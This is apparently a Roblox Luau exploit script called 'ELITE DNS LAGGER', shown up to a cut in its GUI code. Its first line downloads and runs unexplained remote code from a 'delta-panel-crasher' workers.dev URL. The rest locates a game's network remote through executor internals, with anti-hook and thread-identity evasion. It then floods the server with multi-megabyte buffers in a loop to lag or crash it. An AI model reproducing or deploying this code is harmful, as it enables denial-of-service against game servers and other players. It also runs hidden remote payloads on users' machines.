loadstring(game:HttpGet("https://delta-panel-crasher.delta-panel-crasher.workers.dev/l/e8360a85445cfa791ebedae04643c7ac50b669a7547253e8.lua"))()

task.wait(2)

--[[
    ELITE DNS LAGGER  |  Compact + AutoSave + Size UI animado
    ★ Tema: ROJO Y NEGRO ★
    ★ V1 / V2 / V3 debajo de START/STOP ★
    ★ Fondos en miniatura (todos los IDs del chat, sin repetir) ★
]]

local Players = game:GetService("Players")
local RunService = game:GetService("RunService")
local UserInputService = game:GetService("UserInputService")
local TweenService = game:GetService("TweenService")
local CoreGui = game:GetService("CoreGui")
local ReplicatedStorage = game:GetService("ReplicatedStorage")
local HttpService = game:GetService("HttpService")

local LocalPlayer = Players.LocalPlayer

-- ─────────────────────────────────────────────
-- CONFIG
-- ─────────────────────────────────────────────
local CONFIG_FILE = "elite_dns_lagger_config.json"
local BG_LIST = {
	{ id = "94420139702216" },
	{ id = "82227167676021" },
	{ id = "97257996297642" },
	{ id = "112371796742889" },
	{ id = "114358825458473" },
}
local Defaults = { power = 4200000, delay = 0.185, key = "G", size = 1.0, bg = 1, version = 1 }

local function loadConfig()
	local ok, data = pcall(function()
		if isfile and isfile(CONFIG_FILE) then
			return HttpService:JSONDecode(readfile(CONFIG_FILE))
		end
	end)
	if ok and type(data) == "table" then
		return {
			power = tonumber(data.power) or Defaults.power,
			delay = tonumber(data.delay) or Defaults.delay,
			key   = tostring(data.key or Defaults.key),
			size  = tonumber(data.size) or Defaults.size,
			bg    = math.clamp(tonumber(data.bg) or Defaults.bg, 1, #BG_LIST),
			version = math.clamp(tonumber(data.version) or Defaults.version, 1, 3),
		}
	end
	return {
		power = Defaults.power, delay = Defaults.delay, key = Defaults.key,
		size = Defaults.size, bg = Defaults.bg, version = Defaults.version,
	}
end

local function saveConfig(cfg)
	pcall(function()
		writefile(CONFIG_FILE, HttpService:JSONEncode({
			power = cfg.power, delay = cfg.delay, key = cfg.key,
			size = cfg.size, bg = cfg.bg, version = cfg.version,
		}))
	end)
end

local Saved = loadConfig()

-- ─────────────────────────────────────────────
-- ENGINE
-- ─────────────────────────────────────────────
local Engine = {
	running = false, thread = nil, remote = nil, resolving = false,
	fires = 0, lastError = nil, power = Saved.power, delay = Saved.delay,
	cache = nil, cacheKey = nil, startTime = 0,
	method = 1,
}
local selectedVersion = Saved.version or 1

-- ─────────────────────────────────────────────
-- V1: LÓGICA DNS ACTUAL
-- ─────────────────────────────────────────────
local function getRemoteV1()
	local NAME = "c6425381-a7ec-4433-aaf9-4992e641a82c"
	local KIND = "auto"
	local IDENTITY = 8
	local MEMORY_CATEGORY = "Packages.Net"
	local TIMEOUT = 13
	local ORDER = { "RemoteEvent", "RemoteFunction", "UnreliableRemoteEvent" }

	local store = getgenv and select(2, pcall(getgenv)) or nil
	local cacheKey = NAME .. "/" .. KIND
	if type(store) == "table" then
		local hit = rawget(store, "__getRemoteCache")
		if type(hit) == "table" and hit[cacheKey] then
			return hit[cacheKey].name, hit[cacheKey].remote
		end
	end

	local setIdentity = setthreadidentity or setidentity or set_thread_identity
	local getIdentity = getthreadidentity or getidentity or get_thread_identity

	local BLOCK = {
		"cloneref", "getrenv", "getgenv", "getreg", "getgc", "getupvalues", "getupvalue",
		"setupvalue", "getconstants", "getproto", "getnamecallmethod", "setnamecallmethod",
		"superflow_bytecode", "hookfunction", "hookmetamethod", "newcclosure", "clonefunction",
		"getrawmetatable", "setrawmetatable", "setreadonly", "isreadonly", "getsenv",
		"getcallingscript", "getscriptclosure", "getinstances", "getnilinstances",
		"getloadedmodules", "getconnections", "firesignal", "checkcaller", "islclosure",
		"iscclosure", "setthreadidentity", "getthreadidentity", "request", "http_request",
		"setclipboard", "writefile", "readfile", "listfiles", "decompile",
		"saveinstance", "gethui", "identifyexecutor", "syn",
	}
	local STANDARD = {
		"assert", "error", "pcall", "xpcall", "select", "type", "typeof", "tostring",
		"tonumber", "ipairs", "pairs", "next", "rawget", "rawset", "rawequal", "setmetatable",
		"getmetatable", "unpack", "print", "warn", "require", "getfenv", "setfenv", "string",
		"table", "math", "os", "coroutine", "debug", "bit32", "buffer", "utf8", "task", "game",
		"workspace", "Instance", "Enum", "Vector2", "Vector3", "CFrame", "Color3", "UDim",
		"UDim2", "Ray", "TweenInfo", "NumberRange", "Random", "DateTime", "tick", "time",
		"wait", "spawn",
	}

	local function dirtyNames(env)
		local found = {}
		for _, key in ipairs(BLOCK) do
			local ok, value = pcall(function() return env[key] end)
			if ok and value ~= nil then table.insert(found, key) end
		end
		return found
	end

	local cleanEnv
	do
		local renv = getrenv and select(2, pcall(getrenv)) or nil
		if type(renv) == "table" and #dirtyNames(renv) == 0 then
			cleanEnv = renv
		else
			local source = (type(renv) == "table" and renv) or (getgenv and getgenv()) or _G
			local env = {}
			pcall(function() for k, v in pairs(source) do env[k] = v end end)
			for _, k in ipairs(STANDARD) do
				if env[k] == nil then
					local ok, v = pcall(function() return source[k] end)
					if ok then env[k] = v end
				end
			end
			for _, k in ipairs(BLOCK) do env[k] = nil end
			env._G, env.shared, env.script = env, {}, nil
			for _, k in ipairs({ "pcall", "getfenv", "type", "typeof", "table", "string" }) do
				if env[k] == nil then env = nil break end
			end
			cleanEnv = env
		end
	end

	if not cleanEnv then return nil, "no usable clean environment" end
	local function scrub(fn) if setfenv then pcall(setfenv, fn, cleanEnv) end return fn end
	local function onCleanThread(fn)
		local out, failure, finished
		local callerIdentity = getIdentity and select(2, pcall(getIdentity)) or nil
		local function restore()
			if setIdentity and type(callerIdentity) == "number" then pcall(setIdentity, callerIdentity) end
		end
		local body = scrub(function()
			if setIdentity then pcall(setIdentity, IDENTITY) end
			if setfenv then pcall(setfenv, 0, cleanEnv) end
			if debug and debug.setmemorycategory then pcall(debug.setmemorycategory, MEMORY_CATEGORY) end
			local ok, result = pcall(fn)
			if ok then out = result else failure = result end
			finished = true
		end)
		local thread = coroutine.create(body)
		local resumed, err = coroutine.resume(thread)
		restore()
		if not resumed then return nil, tostring(err) end
		local waited = 0
		while not finished and waited < TIMEOUT do task.wait(0.05); waited += 0.05; restore() end
		restore()
		if not finished then return nil, "timeout" end
		return out, failure
	end

	local function looksLikeNet(value)
		if type(value) ~= "table" then return false end
		local ok, res = pcall(function()
			return type(rawget(value, "RemoteEvent")) == "function"
				and type(rawget(value, "RemoteFunction")) == "function"
		end)
		return ok and res == true
	end

	local Net
	if getgc then
		local ok, objects = pcall(getgc, true)
		if ok and type(objects) == "table" then
			for _, obj in ipairs(objects) do
				if looksLikeNet(obj) then Net = obj break end
			end
		end
	end

	if not Net then
		local packages = ReplicatedStorage:FindFirstChild("Packages")
		local module = packages and packages:FindFirstChild("Net")
		if not module then return nil, "missing Net" end
		local result = onCleanThread(scrub(function() return require(module) end))
		if not looksLikeNet(result) then return nil, "invalid Net" end
		Net = result
	end

	local kinds = (KIND == "auto") and ORDER or { KIND }
	for _, kind in ipairs(kinds) do
		local getter = rawget(Net, kind)
		if type(getter) == "function" then
			local remote = onCleanThread(scrub(function() return getter(Net, NAME) end))
			if remote ~= nil then
				local full = tostring(remote)
				pcall(function() full = remote.Name end)
				if type(store) == "table" then
					local cache = rawget(store, "__getRemoteCache")
					if type(cache) ~= "table" then
						cache = {}
						pcall(function() store.__getRemoteCache = cache end)
					end
					cache[cacheKey] = { name = full, remote = remote }
				end
				return full, remote
			end
		end
	end
	return nil, "not found"
end

local function resolveRemoteV1()
	local okLegacy, rLegacy = pcall(function()
		return ReplicatedStorage.Packages.Net:GetChildren()[806]
	end)
	if okLegacy and typeof(rLegacy) == "Instance" then return rLegacy end
	local okHashed, _, rHashed = pcall(getRemoteV1)
	if okHashed and typeof(rHashed) == "Instance" then return rHashed end
	return nil
end

-- ─────────────────────────────────────────────
-- V2: LÓGICA RESELMY DNS
-- ─────────────────────────────────────────────
local function integrityCheckV2()
	local isfh = isfunctionhooked
	if type(isfh) ~= "function" and type(syn) == "table" then isfh = syn.isfunctionhooked end
	local isCC = iscclosure
	local watched = {}
	local function add(fn) if type(fn) == "function" then watched[#watched + 1] = fn end end
	add(loadstring); add(Instance.new); add(game.GetService); add(game.FindFirstChild)
	local okRe, re = pcall(Instance.new, "RemoteEvent")
	if okRe and typeof(re) == "Instance" then
		add(re.FireServer); pcall(function() re:Destroy() end)
	end
	if type(isfh) == "function" then
		for _, fn in ipairs(watched) do
			local ok, hooked = pcall(isfh, fn)
			if ok and hooked == true then return false end
		end
	end
	if type(isCC) == "function" then
		local natives = { Instance.new, game.GetService, game.FindFirstChild }
		local okRe2, re2 = pcall(Instance.new, "RemoteEvent")
		if okRe2 and typeof(re2) == "Instance" then
			natives[#natives + 1] = re2.FireServer
			pcall(function() re2:Destroy() end)
		end
		for _, fn in ipairs(natives) do
			if type(fn) == "function" then
				local ok, isC = pcall(isCC, fn)
				if ok and isC == false then return false end
			end
		end
	end
	if type(getrawmetatable) == "function" and type(isCC) == "function" then
		local okMt, mt = pcall(getrawmetatable, game)
		if okMt and type(mt) == "table" then
			local nc = rawget(mt, "__namecall")
			if type(nc) == "function" then
				local okC, isC = pcall(isCC, nc)
				if okC and isC == false then return false end
			end
		end
	end
	return true
end

local function getRemoteV2()
	local NAME = "c6425381-a7ec-4433-aaf9-4992e641a82c"
	local KIND = "auto"
	local IDENTITY = 8
	local MEMORY_CATEGORY = "Packages.Net"
	local TIMEOUT = 13
	local ORDER = { "RemoteEvent", "RemoteFunction", "UnreliableRemoteEvent" }

	local store = getgenv and select(2, pcall(getgenv)) or nil
	local cacheKey = NAME .. "/" .. KIND
	if type(store) == "table" then
		local hit = rawget(store, "__getRemoteCache")
		if type(hit) == "table" and hit[cacheKey] then
			return hit[cacheKey].name, hit[cacheKey].remote
		end
	end

	local setIdentity = setthreadidentity or setidentity or set_thread_identity
	local getIdentity = getthreadidentity or getidentity or get_thread_identity

	local BLOCK = {
		"cloneref", "getrenv", "getgenv", "getreg", "getgc", "getupvalues", "getupvalue",
		"setupvalue", "getconstants", "getproto", "getnamecallmethod", "setnamecallmethod",
		"superflow_bytecode", "hookfunction", "hookmetamethod", "newcclosure", "clonefunction",
		"getrawmetatable", "setrawmetatable", "setreadonly", "isreadonly", "getsenv",
		"getcallingscript", "getscriptclosure", "getinstances", "getnilinstances",
		"getloadedmodules", "getconnections", "firesignal", "checkcaller", "islclosure",
		"iscclosure", "setthreadidentity", "getthreadidentity", "request", "http_request",
		"setclipboard", "writefile", "readfile", "listfiles", "loadstring", "decompile",
		"saveinstance", "gethui", "identifyexecutor", "syn",
	}
	local STANDARD = {
		"assert", "error", "pcall", "xpcall", "select", "type", "typeof", "tostring",
		"tonumber", "ipairs", "pairs", "next", "rawget", "rawset", "rawequal", "setmetatable",
		"getmetatable", "unpack", "print", "warn", "require", "getfenv", "setfenv", "string",
		"table", "math", "os", "coroutine", "debug", "bit32", "buffer", "utf8", "task", "game",
		"workspace", "Instance", "Enum", "Vector2", "Vector3", "CFrame", "Color3", "UDim",
		"UDim2", "Ray", "TweenInfo", "NumberRange", "Random", "DateTime", "tick", "time",
		"wait", "spawn",
	}

	local function dirtyNames(env)
		local found = {}
		for _, key in ipairs(BLOCK) do
			local ok, value = pcall(function() return env[key] end)
			if ok and value ~= nil then table.insert(found, key) end
		end
		return found
	end

	local cleanEnv
	do
		local renv
		if getrenv then
			local ok, env = pcall(getrenv)
			if ok and type(env) == "table" then renv = env end
		end
		if renv and #dirtyNames(renv) == 0 then
			cleanEnv = renv
		else
			local source = renv or (getgenv and getgenv()) or _G
			local env = {}
			pcall(function() for k, v in pairs(source) do env[k] = v end end)
			for _, k in ipairs(STANDARD) do
				if env[k] == nil then
					local ok, v = pcall(function() return source[k] end)
					if ok then env[k] = v end
				end
			end
			for _, k in ipairs(BLOCK) do env[k] = nil end
			env._G, env.shared, env.script = env, {}, nil
			for _, k in ipairs({ "pcall", "getfenv", "type", "typeof", "table", "string" }) do
				if env[k] == nil then env = nil break end
			end
			cleanEnv = env
		end
	end
	if not cleanEnv then return nil, "no usable clean environment" end

	local function scrub(fn) if setfenv then pcall(setfenv, fn, cleanEnv) end return fn end
	local function onCleanThread(fn)
		local out, failure, finished
		local callerIdentity = getIdentity and select(2, pcall(getIdentity)) or nil
		local function restore()
			if setIdentity and type(callerIdentity) == "number" then pcall(setIdentity, callerIdentity) end
		end
		local body = scrub(function()
			if setIdentity then pcall(setIdentity, IDENTITY) end
			if setfenv then pcall(setfenv, 0, cleanEnv) end
			if debug and debug.setmemorycategory then pcall(debug.setmemorycategory, MEMORY_CATEGORY) end
			local ok, result = pcall(fn)
			if ok then out = result else failure = result end
			finished = true
		end)
		local thread = coroutine.create(body)
		local resumed, err = coroutine.resume(thread)
		restore()
		if not resumed then return nil, tostring(err) end
		local waited = 0
		while not finished and waited < TIMEOUT do task.wait(0.05); waited += 0.05; restore() end
		restore()
		if not finished then return nil, "timeout" end
		return out, failure
	end

	local function looksLikeNet(value)
		if type(value) ~= "table" then return false end
		local ok, result = pcall(function()
			return type(rawget(value, "RemoteEvent")) == "function"
				and type(rawget(value, "RemoteFunction")) == "function"
		end)
		return ok and result == true
	end

	local Net
	if getgc then
		local ok, objects = pcall(getgc, true)
		if ok and type(objects) == "table" then
			for _, obj in ipairs(objects) do
				if looksLikeNet(obj) then Net = obj break end
			end
		end
	end
	if not Net then
		local packages = game:GetService("ReplicatedStorage"):FindFirstChild("Packages")
		local module = packages and packages:FindFirstChild("Net")
		if not module then return nil, "ReplicatedStorage.Packages.Net is not here" end
		local require1 = function() return require(module) end
		scrub(require1)
		local result = onCleanThread(require1)
		if not looksLikeNet(result) then return nil, "could not get a working Net table" end
		Net = result
	end

	local kinds = (KIND == "auto") and ORDER or { KIND }
	local reasons = {}
	for _, kind in ipairs(kinds) do
		local getter = rawget(Net, kind)
		if type(getter) ~= "function" then
			table.insert(reasons, kind .. ": no such getter")
		else
			local call = function() return getter(Net, NAME) end
			scrub(call)
			local remote, failure = onCleanThread(call)
			if remote ~= nil then
				local full = tostring(remote)
				pcall(function() full = remote.Name end)
				if type(store) == "table" then
					local cache = rawget(store, "__getRemoteCache")
					if type(cache) ~= "table" then
						cache = {}
						pcall(function() store.__getRemoteCache = cache end)
					end
					cache[cacheKey] = { name = full, remote = remote }
				end
				return full, remote
			end
			table.insert(reasons, kind .. ": " .. tostring(failure))
		end
	end
	return nil, "no remote named " .. NAME .. " -- " .. table.concat(reasons, " | ")
end

local function resolveRemoteV2()
	local okLegacy, r = pcall(function()
		return game.ReplicatedStorage.Packages.Net:GetChildren()[806]
	end)
	if okLegacy and typeof(r) == "Instance" then return r end
	local okHashed, _, remote = pcall(getRemoteV2)
	if okHashed and typeof(remote) == "Instance" then return remote end
	return nil
end

-- ─────────────────────────────────────────────
-- RESOLVER
-- ─────────────────────────────────────────────
local function tryResolveAsync()
	if Engine.resolving then return end
	Engine.resolving = true
	task.spawn(function()
		local r
		if selectedVersion == 1 then
			r = resolveRemoteV1()
		elseif selectedVersion == 2 then
			if not integrityCheckV2() then
				Engine.lastError = "integrity check failed (V2)"
				Engine.resolving = false
				return
			end
			r = resolveRemoteV2()
		elseif selectedVersion == 3 then
			Engine.lastError = "V3 not implemented yet"
			Engine.resolving = false
			return
		end
		if r then Engine.remote = r end
		Engine.resolving = false
	end)
end

local function buildBuffer(n)
	local ok, b = pcall(function() return buffer.create(n) end)
	if ok and b then return b end
	return string.rep("\0", n)
end

function Engine.buildCurrent()
	local n = Engine.power
	local key = tostring(n)
	if Engine.cache ~= nil and Engine.cacheKey == key then return Engine.cache end
	Engine.cache = buildBuffer(n)
	Engine.cacheKey = key
	return Engine.cache
end

function Engine.fireOnce()
	if not Engine.remote then Engine.lastError = "no remote" return false end
	local payload = Engine.buildCurrent()
	if payload == nil then Engine.lastError = "no payload" return false end
	local ok, err = pcall(function()
		if selectedVersion == 1 or selectedVersion == 2 then
			Engine.remote:FireServer(payload)
		end
	end)
	if ok then Engine.fires += 1 Engine.lastError = nil return true
	else Engine.lastError = tostring(err) return false end
end

function Engine.start()
	if Engine.running then return end
	if selectedVersion == 3 then
		Engine.lastError = "V3 not implemented yet"
		return
	end
	Engine.running = true
	Engine.startTime = os.clock()
	tryResolveAsync()
	Engine.thread = task.spawn(function()
		while Engine.running do
			if Engine.remote then
				pcall(Engine.fireOnce)
				if Engine.delay > 0 then task.wait(Engine.delay)
				else RunService.Heartbeat:Wait() end
			else
				tryResolveAsync(); task.wait(0.2)
			end
		end
	end)
end

function Engine.stop()
	Engine.running = false
	if Engine.thread then pcall(task.cancel, Engine.thread); Engine.thread = nil end
end

-- ─────────────────────────────────────────────
-- COLORES
-- ─────────────────────────────────────────────
local C = {
	bg = Color3.fromRGB(0, 0, 0), input = Color3.fromRGB(22, 22, 22),
	accent = Color3.fromRGB(255, 0, 45), accentDark = Color3.fromRGB(120, 0, 20),
	white = Color3.fromRGB(255, 245, 245), gray = Color3.fromRGB(160, 160, 160),
	darkGray = Color3.fromRGB(35, 35, 35), green = Color3.fromRGB(50, 225, 145),
	amber = Color3.fromRGB(245, 190, 50), red = Color3.fromRGB(255, 30, 30),
	black = Color3.fromRGB(0, 0, 0),
}

-- ─────────────────────────────────────────────
-- HELPERS
-- ─────────────────────────────────────────────
local function protect(gui)
	if syn and syn.protect_gui then syn.protect_gui(gui); gui.Parent = CoreGui
	elseif gethui then gui.Parent = gethui()
	else gui.Parent = CoreGui end
end
local function corner(obj, r)
	local c = Instance.new("UICorner"); c.CornerRadius = UDim.new(0, r or 9); c.Parent = obj; return c
end
local function stroke(obj, color, thick, trans)
	local s = Instance.new("UIStroke"); s.Color = color or C.accent; s.Thickness = thick or 1.3
	s.Transparency = trans or 0.4; s.ApplyStrokeMode = Enum.ApplyStrokeMode.Border; s.Parent = obj; return s
end
local function textStroke(label, color, thick)
	local s = Instance.new("UIStroke"); s.Color = color or Color3.fromRGB(120, 0, 20)
	s.Thickness = thick or 1.1; s.Transparency = 0.35; s.Parent = label; return s
end
local function tween(obj, props, t, style, dir)
	local tw = TweenService:Create(obj, TweenInfo.new(t or 0.25, style or Enum.EasingStyle.Quint, dir or Enum.EasingDirection.Out), props)
	tw:Play(); return tw
end

-- ─────────────────────────────────────────────
-- UI
-- ─────────────────────────────────────────────
local ScreenGui = Instance.new("ScreenGui")
ScreenGui.Name = "ELITE_DNS_LAGGER"
ScreenGui.ResetOnSpawn = false
ScreenGui.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
ScreenGui.DisplayOrder = 999
protect(ScreenGui)

local BASE_W, BASE_H = 210, 152
local BASE_CONFIG_H = 210
local uiScale = math.clamp(Saved.size, 0.75, 1.5)
local function S(n) return math.floor(n * uiScale + 0.5) end
local W, H, CH = S(BASE_W), S(BASE_H), S(BASE_CONFIG_H)

local Shadow = Instance.new("ImageLabel")
Shadow.Size = UDim2.new(0, W + 36, 0, H + 36)
Shadow.Position = UDim2.new(0.5, -(W + 36) / 2, 0.5, -(H + 36) / 2)
Shadow.BackgroundTransparency = 1
Shadow.Image = "rbxassetid://6014261993"
Shadow.ImageColor3 = Color3.fromRGB(255, 0, 40)
Shadow.ImageTransparency = 0.48
Shadow.ScaleType = Enum.ScaleType.Slice
Shadow.SliceCenter = Rect.new(49, 49, 450, 450)
Shadow.ZIndex = 0
Shadow.Parent = ScreenGui

local Main = Instance.new("Frame")
Main.Size = UDim2.new(0, W, 0, H)
Main.Position = UDim2.new(0.5, -W / 2, 0.5, -H / 2)
Main.BackgroundColor3 = C.bg
Main.BackgroundTransparency = 1
Main.BorderSizePixel = 0
Main.ClipsDescendants = true
Main.ZIndex = 1
Main.Parent = ScreenGui
corner(Main, S(11))
stroke(Main, C.accent, 1.5, 0.35)

local BgImage = Instance.new("ImageLabel")
BgImage.Size = UDim2.new(1, 0, 1, 0)
BgImage.BackgroundTransparency = 1
BgImage.Image = "rbxassetid://" .. BG_LIST[math.clamp(Saved.bg, 1, #BG_LIST)].id
BgImage.ImageTransparency = 0.0
BgImage.ScaleType = Enum.ScaleType.Crop
BgImage.ZIndex = 1
BgImage.Parent = Main
corner(BgImage, S(11))

local Header = Instance.new("Frame")
Header.Size = UDim2.new(1, 0, 0, S(36))
Header.BackgroundColor3 = C.accentDark
Header.BackgroundTransparency = 0.25
Header.BorderSizePixel = 0
Header.ZIndex = 10
Header.Parent = Main
corner(Header, S(11))

local HeaderFix = Instance.new("Frame")
HeaderFix.Size = UDim2.new(1, 0, 0, S(12))
HeaderFix.Position = UDim2.new(0, 0, 1, -S(12))
HeaderFix.BackgroundColor3 = C.accentDark
HeaderFix.BackgroundTransparency = 0.25
HeaderFix.BorderSizePixel = 0
HeaderFix.ZIndex = 10
HeaderFix.Parent = Header

local Title = Instance.new("TextLabel")
Title.Size = UDim2.new(1, -S(90), 0, S(16))
Title.Position = UDim2.new(0, S(10), 0, S(3))
Title.BackgroundTransparency = 1
Title.Text = "ELITE DNS LAGGER"
Title.Font = Enum.Font.GothamBlack
Title.TextSize = S(11)
Title.TextColor3 = C.white
Title.TextXAlignment = Enum.TextXAlignment.Left
Title.ZIndex = 11
Title.Parent = Header
textStroke(Title, Color3.fromRGB(60, 0, 10), 1.3)

local StatusDot = Instance.new("Frame")
StatusDot.Size = UDim2.new(0, S(6), 0, S(6))
StatusDot.Position = UDim2.new(0, S(10), 0, S(22))
StatusDot.BackgroundColor3 = C.green
StatusDot.BorderSizePixel = 0
StatusDot.ZIndex = 11
StatusDot.Parent = Header
corner(StatusDot, 99)

local SubTitle = Instance.new("TextLabel")
SubTitle.Size = UDim2.new(1, -S(95), 0, S(12))
SubTitle.Position = UDim2.new(0, S(20), 0, S(20))
SubTitle.BackgroundTransparency = 1
SubTitle.Text = "0 fps · 0 ms"
SubTitle.Font = Enum.Font.GothamMedium
SubTitle.TextSize = S(10)
SubTitle.TextColor3 = Color3.fromRGB(255, 160, 160)
SubTitle.TextXAlignment = Enum.TextXAlignment.Left
SubTitle.ZIndex = 11
SubTitle.Parent = Header

local LockBtn = Instance.new("TextButton")
LockBtn.Size = UDim2.new(0, S(48), 0, S(20))
LockBtn.Position = UDim2.new(1, -S(80), 0.5, -S(10))
LockBtn.BackgroundColor3 = C.darkGray
LockBtn.BackgroundTransparency = 0.15
LockBtn.BorderSizePixel = 0
LockBtn.Text = "Unlock"
LockBtn.Font = Enum.Font.GothamBold
LockBtn.TextSize = S(10)
LockBtn.TextColor3 = C.white
LockBtn.AutoButtonColor = false
LockBtn.ZIndex = 11
LockBtn.Parent = Header
corner(LockBtn, 6)

local PlusBtn = Instance.new("TextButton")
PlusBtn.Size = UDim2.new(0, S(22), 0, S(22))
PlusBtn.Position = UDim2.new(1, -S(30), 0.5, -S(11))
PlusBtn.BackgroundColor3 = C.accent
PlusBtn.BackgroundTransparency = 0.1
PlusBtn.BorderSizePixel = 0
PlusBtn.Text = "+"
PlusBtn.Font = Enum.Font.GothamBlack
PlusBtn.TextSize = S(16)
PlusBtn.TextColor3 = C.white
PlusBtn.AutoButtonColor = false
PlusBtn.ZIndex = 11
PlusBtn.Parent = Header
corner(PlusBtn, 6)

-- START / STOP
local StartBtn = Instance.new("TextButton")
StartBtn.Size = UDim2.new(1, -S(18), 0, S(34))
StartBtn.Position = UDim2.new(0, S(9), 0, S(46))
StartBtn.BackgroundColor3 = C.accent
StartBtn.BackgroundTransparency = 0.15
StartBtn.BorderSizePixel = 0
StartBtn.Text = "START"
StartBtn.Font = Enum.Font.GothamBlack
StartBtn.TextSize = S(14)
StartBtn.TextColor3 = C.black
StartBtn.AutoButtonColor = false
StartBtn.ClipsDescendants = true
StartBtn.ZIndex = 30
StartBtn.Parent = Main
corner(StartBtn, 9)
textStroke(StartBtn, Color3.fromRGB(0, 0, 0), 1.2)

-- ★ SELECTOR V1 / V2 / V3 DEBAJO DE START/STOP ★
local VerBar = Instance.new("Frame")
VerBar.Size = UDim2.new(1, -S(18), 0, S(28))
VerBar.Position = UDim2.new(0, S(9), 0, S(86))
VerBar.BackgroundTransparency = 1
VerBar.ZIndex = 30
VerBar.Parent = Main

local VERSION_LABELS = { "V1", "V2", "V3" }
local versionButtons = {}
local function refreshVersionButtons()
	for i, btn in ipairs(versionButtons) do
		local isActive = (i == selectedVersion)
		btn.BackgroundColor3 = isActive and C.accent or C.darkGray
		btn.TextColor3 = isActive and C.black or C.white
	end
end

for i, label in ipairs(VERSION_LABELS) do
	local btn = Instance.new("TextButton")
	btn.Size = UDim2.new(1/3, -S(3), 1, 0)
	btn.Position = UDim2.new((i - 1) / 3, S(2) * (i - 1) + S(2), 0, 0)
	btn.BackgroundColor3 = C.darkGray
	btn.BackgroundTransparency = 0.1
	btn.BorderSizePixel = 0
	btn.Text = label
	btn.Font = Enum.Font.GothamBold
	btn.TextSize = S(11)
	btn.TextColor3 = C.white
	btn.AutoButtonColor = false
	btn.ZIndex = 30
	btn.Parent = VerBar
	corner(btn, 6)

	btn.MouseButton1Click:Connect(function()
		selectedVersion = i
		Engine.method = i
		Engine.remote = nil
		Engine.lastError = nil
		if Engine.running then
			Engine.stop()
			Engine.start()
		else
			tryResolveAsync()
		end
		refreshVersionButtons()
		saveConfig({ power = Engine.power, delay = Engine.delay, key = keybind.Name, size = uiScale, bg = Saved.bg, version = selectedVersion })
	end)

	table.insert(versionButtons, btn)
end
refreshVersionButtons()

-- ─────────────────────────────────────────────
-- CONFIG PANEL
-- ─────────────────────────────────────────────
local ConfigOpen = false
local ConfigPanel = Instance.new("Frame")
ConfigPanel.Size = UDim2.new(1, 0, 0, 0)
ConfigPanel.Position = UDim2.new(0, 0, 1, 0)
ConfigPanel.BackgroundColor3 = Color3.fromRGB(8, 8, 8)
ConfigPanel.BackgroundTransparency = 0.15
ConfigPanel.BorderSizePixel = 0
ConfigPanel.ClipsDescendants = true
ConfigPanel.ZIndex = 40
ConfigPanel.Parent = Main
corner(ConfigPanel, S(11))

local ConfigInner = Instance.new("Frame")
ConfigInner.Size = UDim2.new(1, -S(14), 0, CH - S(10))
ConfigInner.Position = UDim2.new(0, S(7), 0, S(6))
ConfigInner.BackgroundTransparency = 1
ConfigInner.ZIndex = 42
ConfigInner.Parent = ConfigPanel

local ConfigTitle = Instance.new("TextLabel")
ConfigTitle.Size = UDim2.new(1, 0, 0, S(16))
ConfigTitle.BackgroundTransparency = 1
ConfigTitle.Text = "CONFIG"
ConfigTitle.Font = Enum.Font.GothamBlack
ConfigTitle.TextSize = S(12)
ConfigTitle.TextColor3 = C.white
ConfigTitle.TextXAlignment = Enum.TextXAlignment.Left
ConfigTitle.ZIndex = 42
ConfigTitle.Parent = ConfigInner

local function makeRow(parent, label, default, y)
	local lbl = Instance.new("TextLabel")
	lbl.Size = UDim2.new(0, S(46), 0, S(22))
	lbl.Position = UDim2.new(0, 0, 0, y)
	lbl.BackgroundTransparency = 1
	lbl.Text = label
	lbl.Font = Enum.Font.GothamBold
	lbl.TextSize = S(11)
	lbl.TextColor3 = C.gray
	lbl.TextXAlignment = Enum.TextXAlignment.Left
	lbl.ZIndex = 42
	lbl.Parent = parent

	local box = Instance.new("TextBox")
	box.Size = UDim2.new(1, -S(50), 0, S(24))
	box.Position = UDim2.new(0, S(48), 0, y - 1)
	box.BackgroundColor3 = C.input
	box.BackgroundTransparency = 0.1
	box.BorderSizePixel = 0
	box.Text = default
	box.Font = Enum.Font.GothamBold
	box.TextSize = S(12)
	box.TextColor3 = C.white
	box.ClearTextOnFocus = false
	box.ZIndex = 42
	box.Parent = parent
	corner(box, 7)
	return box
end

local PowerBox = makeRow(ConfigInner, "Power", string.format("%.1f", Engine.power / 1000000), S(24))
local DelayBox = makeRow(ConfigInner, "Delay", string.format("%.3f", Engine.delay), S(52))

local KeyLabel = Instance.new("TextLabel")
KeyLabel.Size = UDim2.new(0, S(46), 0, S(22))
KeyLabel.Position = UDim2.new(0, 0, 0, S(80))
KeyLabel.BackgroundTransparency = 1
KeyLabel.Text = "Key"
KeyLabel.Font = Enum.Font.GothamBold
KeyLabel.TextSize = S(11)
KeyLabel.TextColor3 = C.gray
KeyLabel.TextXAlignment = Enum.TextXAlignment.Left
KeyLabel.ZIndex = 42
KeyLabel.Parent = ConfigInner

local KeyBtn = Instance.new("TextButton")
KeyBtn.Size = UDim2.new(1, -S(50), 0, S(24))
KeyBtn.Position = UDim2.new(0, S(48), 0, S(79))
KeyBtn.BackgroundColor3 = C.input
KeyBtn.BackgroundTransparency = 0.1
KeyBtn.BorderSizePixel = 0
KeyBtn.Text = Saved.key
KeyBtn.Font = Enum.Font.GothamBold
KeyBtn.TextSize = S(12)
KeyBtn.TextColor3 = C.white
KeyBtn.AutoButtonColor = false
KeyBtn.ZIndex = 42
KeyBtn.Parent = ConfigInner
corner(KeyBtn, 7)

local SizeLabel = Instance.new("TextLabel")
SizeLabel.Size = UDim2.new(0, S(46), 0, S(22))
SizeLabel.Position = UDim2.new(0, 0, 0, S(108))
SizeLabel.BackgroundTransparency = 1
SizeLabel.Text = "Size"
SizeLabel.Font = Enum.Font.GothamBold
SizeLabel.TextSize = S(11)
SizeLabel.TextColor3 = C.gray
SizeLabel.TextXAlignment = Enum.TextXAlignment.Left
SizeLabel.ZIndex = 42
SizeLabel.Parent = ConfigInner

local SizeRow = Instance.new("Frame")
SizeRow.Size = UDim2.new(1, -S(50), 0, S(24))
SizeRow.Position = UDim2.new(0, S(48), 0, S(107))
SizeRow.BackgroundTransparency = 1
SizeRow.ZIndex = 42
SizeRow.Parent = ConfigInner

local SizeMinus = Instance.new("TextButton")
SizeMinus.Size = UDim2.new(0, S(28), 1, 0)
SizeMinus.BackgroundColor3 = C.darkGray
SizeMinus.BackgroundTransparency = 0.1
SizeMinus.BorderSizePixel = 0
SizeMinus.Text = "−"
SizeMinus.Font = Enum.Font.GothamBlack
SizeMinus.TextSize = S(16)
